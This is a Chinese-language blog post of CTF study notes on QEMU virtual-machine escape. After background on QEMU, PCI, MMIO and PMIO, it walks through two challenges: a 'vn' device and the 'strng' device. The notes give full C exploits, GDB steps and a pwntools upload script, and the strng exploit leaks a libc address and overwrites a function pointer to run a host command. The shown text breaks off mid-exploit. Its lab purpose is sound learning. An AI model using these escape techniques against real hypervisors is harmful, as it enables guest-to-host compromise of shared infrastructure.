---
layout: post
title: "关于qemu逃逸的学习笔记"
date: 2026-11-12 17:05:13 +0800
permalink: /qemu/
toc: true
copy_code: true
---

<div class="blank-gap" style="height:2.00em"></div>

## 前置知识

#### qemu

QEMU 是一个在用户态运行、负责模拟各类硬件设备的程序。它与内核态的 KVM 配合实现虚拟化,但正因为其模拟设备的代码需要直接解析客户机传来的不可信数据,才成为了虚拟机逃逸研究中最经典也最富挑战性的攻击目标,而QEMU 作为一个运行在宿主机上的普通用户态进程,为了给虚拟机提供完整的硬件体验,模拟了成百上千种设备(网卡、显卡、磁盘控制器等),这个设备模拟层就是逃逸最核心的攻击面,因为它需要直接解析虚拟机传来的不可信数据

<img src="/md/qemu逃逸/qemu逃逸_img/1_qemu.png" alt="1_qemu" width="850" height="437" loading="lazy" decoding="async" />

**核心架构:**

硬件平台(X86 架构):  最底层的真实物理机(包含真实的 CPU、内存条)

宿主系统(Host):  运行在物理机上的操作系统(如 Linux),后续执行逃逸后,真正拿到权限的地方

Qemu(紫色块):  运行在宿主系统上的一个普通进程,图中画了多个说明一台宿主机可以同时跑很多个虚拟机,支持模拟不同的架构(x86, ARM)

客户机系统(Guest):  运行在 QEMU 进程内部的虚拟机操作系统

APPs(黄色块):  客户机里的用户程序,后续我们所写的 `exp` 程序运行的地方

<div class="blank-gap" style="height:2.00em"></div>

**Qemu模块:**

CPU 模拟:  Guest 里的计算指令,由真实的物理 CPU(配合 KVM 硬件加速)或 QEMU 软件翻译执行

内存模拟:  Guest 以为的物理内存(GPA),实际上是宿主系统分配给 QEMU 进程的一块普通虚拟内存(HVA)

I/O 设备模拟(核心攻击面):  Guest 想要用网卡、显卡、PCI 设备，QEMU 就必须模拟出对应的硬件,后续我们逆向的 `strng` 和 `hitb` 设备就在这一层

<div class="blank-gap" style="height:4.00em"></div>

**内存布局**

GVA：guest virtual address（虚拟机中的虚拟地址）

GPA：guest physical address（虚拟机中的物理地址）

HVA：host virtual address（宿主机中的虚拟地址）

HPA： host physical address（宿主机中的物理地址）

```

                        Guest' processes
                     +--------------------+
Virtual addr space   |                    |
                     +--------------------+									（GVA）
                     |                    |
                     \__   Page Table     \__
                        \                    \
                         |                    |  Guest kernel
                    +----+--------------------+----------------+
Guest's phy. memory |    |                    |                |			（GPA）
                    +----+--------------------+----------------+
                    |                                          |
                    \__                                        \__
                       \                                          \
                        |             QEMU process                 |
                   +----+------------------------------------------+
Virtual addr space |    |                                          | 		（HVA）
                   +----+------------------------------------------+
                   |                                               |
                    \__                Page Table                   \__
                       \                                               \
                        |                                               |
                   +----+-----------------------------------------------++
Physical memory    |    |                                               ||	（HPA）
                   +----+-----------------------------------------------++

```

<div class="blank-gap" style="height:6.00em"></div>

#### pci

PCI是计算机中连接 CPU/内存与外设的总线标准,是客户机发现和访问模拟设备的框架;BAR 是设备暴露给客户机的具体窗口;QEMU 在这些窗口背后的回调,就是逃逸研究要审计的核心代码

<div class="blank-gap" style="height:2.00em"></div>

<img src="/md/qemu逃逸/qemu逃逸_img/2_pci.jpg" alt="2_pci" width="534" height="319" loading="lazy" decoding="async" />

处理器 (CPU):  Guest 的 CPU(比如 Intel Xeon 或 AMD Opteron),在 QEMU 中,它由 KVM 或 TCG 模拟

Bridge/内存控制器 (北桥):  这是连接高速组件(CPU、内存、PCI 总线)的枢纽,在 QEMU 中,通常由 `i440fx` 或 `q35` 芯片组模拟

内存 (RAM):  Guest 物理内存,如前所述,这块内存在宿主机上其实是 QEMU 进程通过 `malloc` 申请的一段普通 HVA 内存

PCI 总线 0 (主总线):  系统的主外围总线,后续我们 `exp` 代码里写的 `0000:00:04.0`,就是指连接在这条总线上的设备

PCI 桥 (PCI Bridge):  连接主总线和子总线的设备,如果设备数量多,或者有不同带宽需求,就会通过桥接器扩展出 `PCI 总线 1`QEMU 中对应的设备名是 `pci-bridge`

LAN / Audio 等外设:  真实的网卡和声卡,在后续的 CTF 题目里,这些位置被替换成了自定义的漏洞设备(如 `strng`、`hitb`),并且可以通过 `-device strng` 这样的命令行参数挂载到 PCI 总线上

<div class="blank-gap" style="height:2.00em"></div>

#### mmio

MMIO是把设备寄存器映射到 CPU 的物理内存地址空间,让 CPU 用普通的 load/store 指令(如 `mov`)就能访问设备,而不需要专门的 I/O 指令,MMIO 是把设备寄存器映射进内存地址空间,让客户机用普通内存访问就能打到 QEMU 的设备回调;这些回调就是逃逸研究要审计的代码

<div class="blank-gap" style="height:2.00em"></div>

#### pmio

PMIO(Port-Mapped I/O,端口映射 I/O)是 x86 架构中与内存地址空间相互独立的一套 I/O 地址空间,设备寄存器可以映射到“I/O 端口”上,CPU 通过专用的 `in` / `out` 指令访问,而不是普通的 `mov` 读写内存

<div class="blank-gap" style="height:2.00em"></div>

#### QOM

QOM 的目标是提供一个统一的模型来规范所有对象的创建、继承和组合,让设备、总线、内存区域等都能以一致的方式被描述和管理,

对象(Object / Instance):  代表一个具体的、可交互的实体,每次在 QEMU 命令行启动一个设备,就会创建一个对象实例,它保存着这个设备独有的状态数据,例如后续我们分析的 `HitbState` 或 `STRNGState` 结构体

类(Class):  代表一种“类型”的共享蓝图,它主要存放函数指针(虚拟方法),定义了这种设备“能做什么”,对于同一种类型,无论创建多少个对象,类也只有一个,在需要时被懒加载创建

<div class="blank-gap" style="height:6.00em"></div>

## 题目练习

### escape_langlang_mountain

题目可在CTF²做,附件也可在CTF²下载

#### 静态分析

来到bin目录可以发现有四个文件,其中名为launch.sh的为启动文件

<img src="/md/qemu逃逸/qemu逃逸_img/3.png" alt="3" width="890" height="281" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

查看launch.sh文件可以知道程序名为vn

<img src="/md/qemu逃逸/qemu逃逸_img/4.png" alt="4" width="740" height="313" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

由于此处去除了符号表,所以我们得根据特征来分析,而我们可以直接寻找github上相关的源码来进行分析

此处我们可以根据 [QEMU educational PCI device](https://github.com/qemu/qemu/blob/master/hw/misc/edu.c)的源码分析

<div class="blank-gap" style="height:2.00em"></div>

查看源码edu.c我们可以发现`edu_class_init`函数进行了初始化,其中有pci的相关信息

<img src="/md/qemu逃逸/qemu逃逸_img/5.png" alt="5" width="779" height="341" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

接下来我们通过ida分析,需要先搜索到对应的`vn_class_init`函数来获取信息

<img src="/md/qemu逃逸/qemu逃逸_img/6.png" alt="6" width="1115" height="711" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/7.png" alt="7" width="1161" height="460" loading="lazy" decoding="async" />

分析可得客户机内可以通过 `lspci` 将设备唯一识别为 `0420:1337`

<div class="blank-gap" style="height:2.00em"></div>

接下来lspci查看是否为`0420:1337`

```bash
./launch.sh			#启动qemu
```

<img src="/md/qemu逃逸/qemu逃逸_img/8.png" alt="8" width="738" height="682" loading="lazy" decoding="async" />

我们可以发现设备号是04,标识号是0420:1337

<div class="blank-gap" style="height:2.00em"></div>

根据源码以及vn_class_init函数的特征,我们假定sub_6D9166为`pci_vn_realize`函数,跟进可以发现特征跟源码中的`pci_edu_realize`非常相似,sub_6D9166函数中只是将edu字符串替换为了vn

<img src="/md/qemu逃逸/qemu逃逸_img/9.png" alt="9" width="886" height="539" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/10.png" alt="10" width="930" height="385" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

sub_54ABB5函数对应的是`memory_region_init_io`函数,对内存进行了处理,而这个函数的第三个参数也就是off_B83E00为`vn_mmio_ops`,指向`MemoryRegionOps`结构,其中包含了 `vn_mmio_read` 和 `vn_mmio_write` 的函数指针

<img src="/md/qemu逃逸/qemu逃逸_img/11.png" alt="11" width="885" height="205" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

##### vn_mmio_read的函数

接下来我们查看`vn_mmio_read`的函数

<img src="/md/qemu逃逸/qemu逃逸_img/12_vn_mmio_read.png" alt="12_vn_mmio_read" width="706" height="444" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/13_Calculator.png" alt="13_Calculator" width="508" height="198" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

我们发现只要a2为0x1F0000即可执行`qmemcpy(vnctf, "vnctf", 5);`将字符串复制到0x137A358的地址上,这个函数是模拟`mmio_read` 函数的功能

<img src="/md/qemu逃逸/qemu逃逸_img/14_copy_vnctf.png" alt="14_copy_vnctf" width="854" height="261" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:6.00em"></div>

##### vn_mmio_write函数

我们直接对这个vnctf按下x查看交叉引用,发现直接来到了`vn_mmio_write`函数,可以发现只要满足条件就可以执行`system("cat flag")`

<img src="/md/qemu逃逸/qemu逃逸_img/15_vn_mmio_write.png" alt="15_vn_mmio_write" width="851" height="429" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

而a2只需要为0x100000即可将"cat flag"赋值给command

<img src="/md/qemu逃逸/qemu逃逸_img/16_command.png" alt="16_command" width="497" height="189" loading="lazy" decoding="async" />

而a2为0x2F0000即可执行`system(command)`

<img src="/md/qemu逃逸/qemu逃逸_img/17_system.png" alt="17_system" width="496" height="184" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

#### gdb调试

终端 1：启动 qemu

```bash
cd ~/work/iot/ctf/qemu逃逸/escape_langlang_mountain/闄勪欢/bin	#替换为自己的路径
export LD_LIBRARY_PATH="$PWD/libs5"
./qemu-system-x86_64 -m 64M --nographic -initrd ./rootfs.cpio -nographic \
  -kernel ./vmlinuz-5.0.5-generic -L pc-bios/ \
  -append "console=ttyS0 root=/dev/ram oops=panic panic=1" \
  -monitor /dev/null -device vn,id=vda
```

<div class="blank-gap" style="height:2.00em"></div>

终端 2：attach

```bash
sudo gdb -nx -q -p $(pgrep -f 'qemu-system-x86_64 -m 64M') \
  -ex 'source /home/chipfesen/pwndbg/gdbinit.py'
```

<img src="/md/qemu逃逸/qemu逃逸_img/18_pwndbg.png" alt="18_pwndbg" width="1484" height="684" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

由于题目给的qemu-system没有开启pie,所以我们可以直接在地址上下断点调试到指定地址

<img src="/md/qemu逃逸/qemu逃逸_img/19_no_pie.png" alt="19_no_pie" width="726" height="502" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

我们想要调试`vn_mmio_write`函数的话,由于该函数是MMIO写回调函数,所以我们需要让guest发起一次mmio访问从而执行到断点

这段代码通过两次读和一次写来触发对应回调

```c
#include <stdio.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <stdint.h>

int main(int argc, char **argv) {
    int fd = open("/sys/bus/pci/devices/0000:00:04.0/resource0", O_RDWR|O_SYNC);
    if (fd < 0) { perror("open"); return 1; }
    volatile uint32_t *p = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);
    if (p == MAP_FAILED) { perror("mmap"); return 1; }
    printf("before: 0x%x\n", p[0]);
    p[0] = 0x41414141;          /* ← 断点在这里命中 */
    printf("after:  0x%x\n", p[0]);
    return 0;
}
```

<div class="blank-gap" style="height:2.00em"></div>

第1步编译

```bash
gcc -static -O2 -o mmap mmap.c     # 必须 -static，guest 没有 libc
```

<div class="blank-gap" style="height:2.00em"></div>

第2步塞进guest

```bash
D=~/work/iot/ctf/qemu逃逸/escape_langlang_mountain/闄勪欢/bin
rm -rf /tmp/rf && mkdir -p /tmp/rf && cd /tmp/rf

cpio -idm < "$D/rootfs.cpio"
```

<div class="blank-gap" style="height:4.00em"></div>

第3步用新initrd启动

```bash
cd ~/work/iot/ctf/qemu逃逸/escape_langlang_mountain/闄勪欢/bin
LD_LIBRARY_PATH="$PWD/libs5" ./qemu-system-x86_64 -m 64M -nographic \
  -initrd ./rootfs-mmap.cpio \
  -kernel ./vmlinuz-5.0.5-generic -L pc-bios/ \
  -append "console=ttyS0 root=/dev/ram oops=panic panic=1" \
  -monitor /dev/null -device vn,id=vda
```

<div class="blank-gap" style="height:2.00em"></div>

第4步gdb下断点

```bash
sudo gdb -nx -q -p $(pgrep -f 'qemu-system-x86_64 -m 64M') \
  -ex 'source /home/chipfesen/pwndbg/gdbinit.py'
```

```
b *0x6D8EF9
b *0x6D8E79
c
```

<img src="/md/qemu逃逸/qemu逃逸_img/20_b.png" alt="20_b" width="1634" height="821" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

第5步在guest 里触发

可以发现我们成功断在了0x6D8E79处,也就是`vn_mmio_read`函数处

```
/mmap
```

<img src="/md/qemu逃逸/qemu逃逸_img/21_mmap.png" alt="21_mmap" width="1634" height="828" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/22_read.png" alt="22_read" width="1381" height="458" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

#### EXP

根据之前的静态分析我们可以得知想要触发`system("cat flag")`的话,我们需要触发一次读来通过`strcmp`校验,两次写来触发相应的回调函数组合成`system("cat flag")`,所以我们先获取mmio的地址,然后进行一次读和两次写

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <unistd.h>
#include <sys/mman.h>

#define VN_DEV    "/sys/devices/pci0000:00/0000:00:04.0/resource0"
#define BAR_SIZE  0x1000000UL      /* vn-mmio 这个 MemoryRegion 的完整大小 */

static volatile unsigned char *mmio_mem;

static void die(const char *msg)
{
    perror(msg);
    exit(EXIT_FAILURE);
}

static uint64_t mmio_read(uint64_t addr)
{
    return *(volatile uint64_t *)(mmio_mem + addr);
}

static void mmio_write(uint64_t addr, uint64_t value)
{
    *(volatile uint64_t *)(mmio_mem + addr) = value;
}

int main(void)
{
    int fd;
    void *p;

    fd = open(VN_DEV, O_RDWR | O_SYNC);
    if (fd < 0)
        die("open " VN_DEV);

    p = mmap(NULL, BAR_SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (p == MAP_FAILED)
        die("mmap");
    mmio_mem = (volatile unsigned char *)p;

    /* 1) 让设备把 "vnctf" 写进内部缓冲区，供后面的 strcmp 校验 */
    printf("[*] read = %#lx\n", (unsigned long)mmio_read(0x1f0000));
    fflush(stdout);

    /* 2) 校验通过 → 设备把 command 设为 "cat flag" */
    mmio_write(0x100000, 1);

    /* 3) 触发 system(command) */
    mmio_write(0x2f0000, 1);
    fflush(stdout);

    return 0;
}
```

<div class="blank-gap" style="height:2.00em"></div>

编译上述exp文件

```c
gcc -static -O2 -o exp exp.c
```

<div class="blank-gap" style="height:2.00em"></div>

将exp写入

```bash
D=~/work/iot/ctf/qemu逃逸/escape_langlang_mountain/闄勪欢/bin
rm -rf /tmp/rf && mkdir -p /tmp/rf && cd /tmp/rf
cpio -idm < "$D/rootfs.cpio"
cp "$D/exp" ./exp && chmod +x ./exp
find . -print0 | cpio --null -o -H newc --quiet > "$D/rootfs-exp.cpio"
cpio -it < "$D/rootfs-exp.cpio" | wc -l      # 应为 368
```

<div class="blank-gap" style="height:2.00em"></div>

启动qemu

```bash
cd ~/work/iot/ctf/qemu逃逸/escape_langlang_mountain/闄勪欢/bin

LD_LIBRARY_PATH="$PWD/libs5" ./qemu-system-x86_64 -m 64M -nographic \
  -initrd ./rootfs-exp.cpio \
  -kernel ./vmlinuz-5.0.5-generic -L pc-bios/ \
  -append "console=ttyS0 root=/dev/ram oops=panic panic=1" \
  -monitor /dev/null -device vn,id=vda
```

<div class="blank-gap" style="height:2.00em"></div>

启动后直接运行exp可以发现我们获得了flag(这个flag文件是我自己在bin目录创建的)

<img src="/md/qemu逃逸/qemu逃逸_img/23_flag.png" alt="23_flag" width="735" height="671" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

#### 远程执行EXP

```python
from pwn import *
import time, os, hashlib
context.log_level = "info"
context.timeout = 60
    
HOST = "1fb465c1578f62354a4a44be.tcp-ctf2.dasctf.com"
io = remote(HOST, 9999, ssl=True, sni=HOST)
    
os.system("gzip -9 -c ./exp > ./exp.gz")
os.system("base64 -w0 ./exp.gz > ./b64_exp")
content = open("./b64_exp", "r").read().strip()
length = len(content)
per_length = 0x200
print("[*] base64 %d 字符, 分 %d 块" % (length, (length + per_length - 1) // per_length))
                                    
# 本地md5,用于传输后核对
local_md5 = hashlib.md5(open("./b64_exp", "rb").read()).hexdigest()
io.sendlineafter("# ", "stty -echo")
io.sendlineafter("# ", "rm -f ./b64_exp ./exp.gz ./exp")
                                    
# 不等提示符,sleep防止串口缓冲溢出丢字符
for i in range(0, length, per_length):
    io.sendline("echo '%s' >> ./b64_exp" % content[i:i + per_length])
    time.sleep(0.008)
    if (i // per_length) % 200 == 0:
        print("    %d/%d" % (i, length))
# 同步:让 guest 回一个标记,确认所有命令都执行完了
io.sendline("echo SYNC_%d_DONE" % length)
io.recvuntil(b"SYNC_%d_DONE" % length, timeout=120)
# 校验:长度 + md5
io.sendlineafter("# ", "wc -c < ./b64_exp")
got_len = int(io.recvline().strip())
io.sendlineafter("# ", "md5sum ./b64_exp | cut -d' ' -f1")
got_md5 = io.recvline().strip().decode()
print("[*] 长度 %d/%d, md5 %s" % (got_len, length, "OK" if got_md5 == local_md5 else "MISMATCH"))
io.sendlineafter("# ", "base64 -d ./b64_exp > ./exp.gz")
io.sendlineafter("# ", "gunzip -f ./exp.gz")
io.sendlineafter("# ", "chmod +x ./exp")
io.sendlineafter("# ", "./exp")
io.interactive()
```

<img src="/md/qemu逃逸/qemu逃逸_img/24_remote.png" alt="24_remote" width="731" height="625" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:6.00em"></div>

### strng

#### 静态分析

##### 启动

 下载题目解压后,发现没有启动脚本,且现在还不知道设备名是什么,那么我们启动qemu输出一下设备名,但是我这里缺少了libdst.so.1

<img src="/md/qemu逃逸/qemu逃逸_img/25_device.png" alt="25_device" width="718" height="151" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

解决后继续让qemu输出一下,可以发现这行的"strng"既不是已知 QEMU 设备,又挂在 PCI 总线,命名不符合任何厂商/总线前缀规范,于是推测strng为设备名

```bash
export LD_LIBRARY_PATH=$PWD/lib
./qemu-system-x86_64 -device help
```

<img src="/md/qemu逃逸/qemu逃逸_img/26_strng.png" alt="26_strng" width="724" height="661" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

接下来编写启动脚本,将其编写为run.sh

```bash
#!/usr/bin/env bash
# Blizzard CTF 2017 - STRNG (QEMU escape) 启动脚本
set -euo pipefail
cd "$(dirname "$0")"

# 本机缺少 libfdt.so.1,使用随包附带的本地库
# 若已执行 sudo apt install libfdt1,可删除下面这段。
if [ -f ./lib/libfdt.so.1 ]; then
    export LD_LIBRARY_PATH="$PWD/lib${LD_LIBRARY_PATH:+:$LD_LIBRARY_PATH}"
fi

# 有 /dev/kvm 才加 -enable-kvm（否则退回 TCG,较慢）
KVM=()
[ -w /dev/kvm ] && KVM=(-enable-kvm)

exec ./qemu-system-x86_64 \
    -m 1G \
    -device strng \
    -hda my-disk.img \
    -hdb my-seed.img \
    -nographic \
    -L pc-bios/ \
    "${KVM[@]}" \
    -device e1000,netdev=net0 \
    -netdev user,id=net0,hostfwd=tcp::5555-:22

```

<div class="blank-gap" style="height:2.00em"></div>

启动后可以发现是ubuntu虚拟机,用户名是ubuntu(默认),密码是passw0rd(my-seed.img中可知)

```bash
qemu-img convert -O raw my-seed.img seed.raw   # qcow2 -> raw，得到 ISO9660
7z l seed.raw                                  # 看目录
7z x -so seed.raw user-data                    # 直接打印 user-data
```

<img src="/md/qemu逃逸/qemu逃逸_img/27_password.png" alt="27_password" width="727" height="616" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

 `qemu-system-x86_64` 没有去除符号表，但是开启了`PIE`,于是我们可以在ida中搜索"strng",来定位关键函数

<div class="blank-gap" style="height:2.00em"></div>

<img src="/md/qemu逃逸/qemu逃逸_img/28_pie.png" alt="28_pie" width="720" height="290" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/29_strng_fc.png" alt="29_strng_fc" width="621" height="188" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

我们从`strng_class_init`函数开始分析,此处我们看出strng的设备为`00:03:0`

<img src="/md/qemu逃逸/qemu逃逸_img/30_class_init.png" alt="30_class_init" width="866" height="374" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/31_pci.png" alt="31_pci" width="739" height="298" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

`strng_mmio_read`  `strng_mmio_write` `strng_pmio_read` `strng_pmio_write` 这四个函数的第一个参数是`void`,我们需要修改为`STRNGState *`来让ida识别到这个结构体

<img src="/md/qemu逃逸/qemu逃逸_img/32_fc.png" alt="32_fc" width="548" height="75" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

将`void`改为注释中的`STRNGState *`即可正确识别到结构体了

<img src="/md/qemu逃逸/qemu逃逸_img/33_mmio_read.png" alt="33_mmio_read" width="1389" height="614" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/34_strng_mmio_read.png" alt="34_strng_mmio_read" width="730" height="269" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

`STRNGState`结构体的定义如下所示

```c
typedef struct {
    PCIDevice pdev;
    MemoryRegion mmio;
    MemoryRegion pmio;
    uint32_t addr;
    uint32_t regs[STRNG_MMIO_REGS];
    void (*srand)(unsigned int seed);
    int (*rand)(void);
    int (*rand_r)(unsigned int *seed);
} STRNGState;

```

<div class="blank-gap" style="height:4.00em"></div>

##### **strng_mmio_read函数**

需要同时满足下列两个条件:

`size == 4`客户机必须以 32 位宽度访问;

`(addr & 3) == 0`: 偏移必须 4 字节对齐

满足条件后会把字节偏移 `addr` 右移 2 位当作索引返回regs数组里面的值

<img src="/md/qemu逃逸/qemu逃逸_img/34_strng_mmio_read.png" alt="34_strng_mmio_read" width="730" height="269" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

##### **strng_mmio_write函数**

n3 = addr >> 2

然后根据n3的值有四个分支选项:

**`n3 == 0` (对应偏移 `0x0`)**

```c
opaque->srand(val);
```

调用 `opaque` 结构体中的 `srand` 函数指针,参数 `val` 完全由客户机控制

<div class="blank-gap" style="height:2.00em"></div>

**`n3 == 1` (对应偏移 `0x4`)**

```c
opaque->regs[1] = opaque->rand(opaque, n3, val);
```

调用 `opaque` 结构体中的 `rand` 函数指针,注意第一个参数就是 `opaque` 本身(即 `rdi` 寄存器),第二个是 `n3`(即 `1`),第三个是 `val`

<div class="blank-gap" style="height:2.00em"></div>

**`n3 == 3` (对应偏移 `0xC`)**

```c
v5 = opaque->rand_r(&opaque->regs[2]);
...
opaque->regs[3] = v5;
```

调用 `opaque` 结构体中的 `rand_r` 函数指针,参数是 `&opaque->regs[2]`(即 `opaque + 8` 的地址)

<div class="blank-gap" style="height:2.00em"></div>

**其他任意 `n3`（包括 2, 4, 5...）**

```c
opaque->regs[(unsigned int)n3] = val;
```

直接写入数组且没有任何边界检查

<div class="blank-gap" style="height:2.00em"></div>

因此只要配合读函数把地址泄露出来,修改 `srand` 指针并写入 `system` 地址,就能完成逃逸

<img src="/md/qemu逃逸/qemu逃逸_img/35_strng_mmio_write.png" alt="35_strng_mmio_write" width="1125" height="650" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

##### **strng_pmio_read函数**

由于addr_1是可控制的,所以第15行的`return opaque->regs[addr_1 >> 2];`可以让我们实现越界读取,用来泄露结构体中 `regs` 数组下面的函数地址

<img src="/md/qemu逃逸/qemu逃逸_img/36_strng_pmio_read.png" alt="36_strng_pmio_read" width="877" height="519" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

##### **strng_pmio_write函数**

**`addr == 0` (写端口 0)**

```c
opaque->addr = val;
```

客户机通过写端口 0,设置 `opaque->addr`(即“目标索引”或“目标偏移”)

<div class="blank-gap" style="height:2.00em"></div>

**`addr == 4` (写端口 4)**
首先检查 `opaque->addr` 是否 4 字节对齐,满足条件则计算数组下标 `n3 = addr_1 >> 2`,然后进入四个分支(与 MMIO 写完全一致)：

- `n3 == 0`：调用 `opaque->srand(val)`
- `n3 == 1`：调用 `opaque->rand(opaque, 4, val)` 并存入 `regs[1]`
- `n3 == 3`：调用 `opaque->rand_r(&opaque->regs[2], 4, val)` 并存入 `regs[3]`
- 其他 `n3`：直接执行 `opaque->regs[n3] = val;`

<img src="/md/qemu逃逸/qemu逃逸_img/37_strng_pmio_write.png" alt="37_strng_pmio_write" width="1233" height="816" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

因为`strng_mmio_write` 函数没有检查 `addr` 的范围,所以我们可以通过执行 `regs[addr] = val`来把一段 ASCII 码写到设备对象 `opaque` 内部 `regs` 数组的特定位置

然后因为`strng_pmio_read` 函数允许通过内部变量 `opaque->addr` 设置任意越界索引,因此我们可以向端口 0 写入 `0x118`和 `0x114`,相当于让设备去读 `regs[0x118/4]`和,也就是 `regs[0x46]` 的位置,读端口 4 拿到数据,再用同样方法读 `0x114` 的位置,通过两次 32 位读取,拼出 `rand_r` 在 QEMU 进程中的完整 64 位绝对地址,绕过 PIE/ASLR,来拿到内存布局

 又因为`rand_r` 和 `system` 都在同一个动态链接库(比如宿主机的 libc 或 QEMU 自身的静态库)里,我们可以算出两者的偏移差为 `0xa5f0`,得到 `system` 的绝对地址,接着用 `pmio_write(0, 0x114)` 和 `0x118` 将索引指回 `rand_r` 所在的地址,写入 `system` 的完整 64 位地址,将设备结构体里的 `opaque->rand_r` 指针替换成 `system` 函数的地址

最后回看 `strng_pmio_write` 的代码,当客户机向端口 0 写入 `0xc` 时,设备内部计算出 `n3 = addr >> 2 = 3`,接着向端口 4 发起写,代码会进入 `n3 == 3` 的分支

```c
opaque->regs[3] = opaque->rand_r(&opaque->regs[2], 4, val);
```

然而因为上一步我们将`opaque->rand_r`的地址改为了`system`的地址,且第一个参数是 `&opaque->regs[2]`,我们在第一步可以把 `"cat '/home/chipfesen/work/iot/ctf/qemu逃逸/strng/flag'>&2"` 放在 `&opaque->regs[2]` 的位置,使得QEMU在宿主机的用户态执行 `system("cat .../flag >&2")`,使得成功在终端打印出宿主机上的 flag,完成虚拟机逃逸

<div class="blank-gap" style="height:2.00em"></div>

#### EXP

接下来我们开始编写exp,flag是我自己创建的flag

<div class="blank-gap" style="height:2.00em"></div>

下面获取一下PMIO(端口 I/O)的基地址

```
lspci -v
```

<img src="/md/qemu逃逸/qemu逃逸_img/38_PMIO.png" alt="38_PMIO" width="660" height="200" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

获取SYSTEM_DELTA

泄漏出来的 rand_r 是运行时地址 = libc 基址 + rand_r 的符号偏移,system 和 rand_r 在同一个 libc 里,两者的相对偏移是编译时就固定的,基址随 ASLR 变化,但差值不变,所以只需要一个常数,不需要知道基址

```bash
readelf -sW /lib/x86_64-linux-gnu/libc.so.6 | grep -E ' (system|rand_r)@@'
```

<img src="/md/qemu逃逸/qemu逃逸_img/39_SYSTEM_DELTA.png" alt="39_SYSTEM_DELTA" width="1019" height="156" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

获取rand_r的偏移

<img src="/md/qemu逃逸/qemu逃逸_img/40_rand_r.png" alt="40_rand_r" width="1160" height="341" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

脚本编写

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <stdint.h>
#include <sys/mman.h>
#include <sys/io.h>
#include <unistd.h>
#include <inttypes.h>

#define PMIO_BASE 0xc050
#define SYSTEM_DELTA 0xa5f0

static unsigned char *mmio_mem;

static inline uint32_t mmio_read(uint32_t idx) { return ((volatile uint32_t *)mmio_mem)[idx]; }
static inline void mmio_write(uint32_t idx, uint32_t v) { ((volatile uint32_t *)mmio_mem)[idx] = v; }
static void pmio_write(uint32_t off, uint32_t val) { outl(val, PMIO_BASE + off); }
static uint32_t pmio_read(uint32_t off) { return inl(PMIO_BASE + off); }

static void die(const char *m) { perror(m); exit(1); }

static void put_str(uint32_t idx, const char *s)
{
    uint32_t n = (strlen(s) + 4) / 4 + 1;   // 向上取整到 4 字节 + 多一个 0 字节的 dword
    char *buf = calloc(1, n * 4);           // calloc 保证结尾是 0
    strcpy(buf, s);
    /* 先写高位,最后写 idx: 写 regs[3] 会触发 case 3 -> rand_r(&regs[2]) 改写 regs[2] */
    for (uint32_t i = n; i-- > 0; )         // 从高到低写
        mmio_write(idx + i, ((uint32_t *)buf)[i]);
    mmio_write(idx, ((uint32_t *)buf)[0]);  // 最后再补一次 idx
    free(buf);
}

int main(void)
{
    setbuf(stdout, NULL);
    int fd = open("/sys/devices/pci0000:00/0000:00:03.0/resource0", O_RDWR | O_SYNC);
    if (fd < 0) die("open resource0");
    mmio_mem = mmap(0, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (mmio_mem == MAP_FAILED) die("mmap");
    if (iopl(3) != 0) die("iopl");

    put_str(2, ":;cat '/home/chipfesen/work/iot/ctf/qemu逃逸/strng/flag'>&2");

    pmio_write(0, 0x114); uint64_t lo = pmio_read(4);
    pmio_write(0, 0x118); uint64_t hi = pmio_read(4);
    uint64_t rand_r_addr = lo | (hi << 32);
    uint64_t system_addr = rand_r_addr + SYSTEM_DELTA;
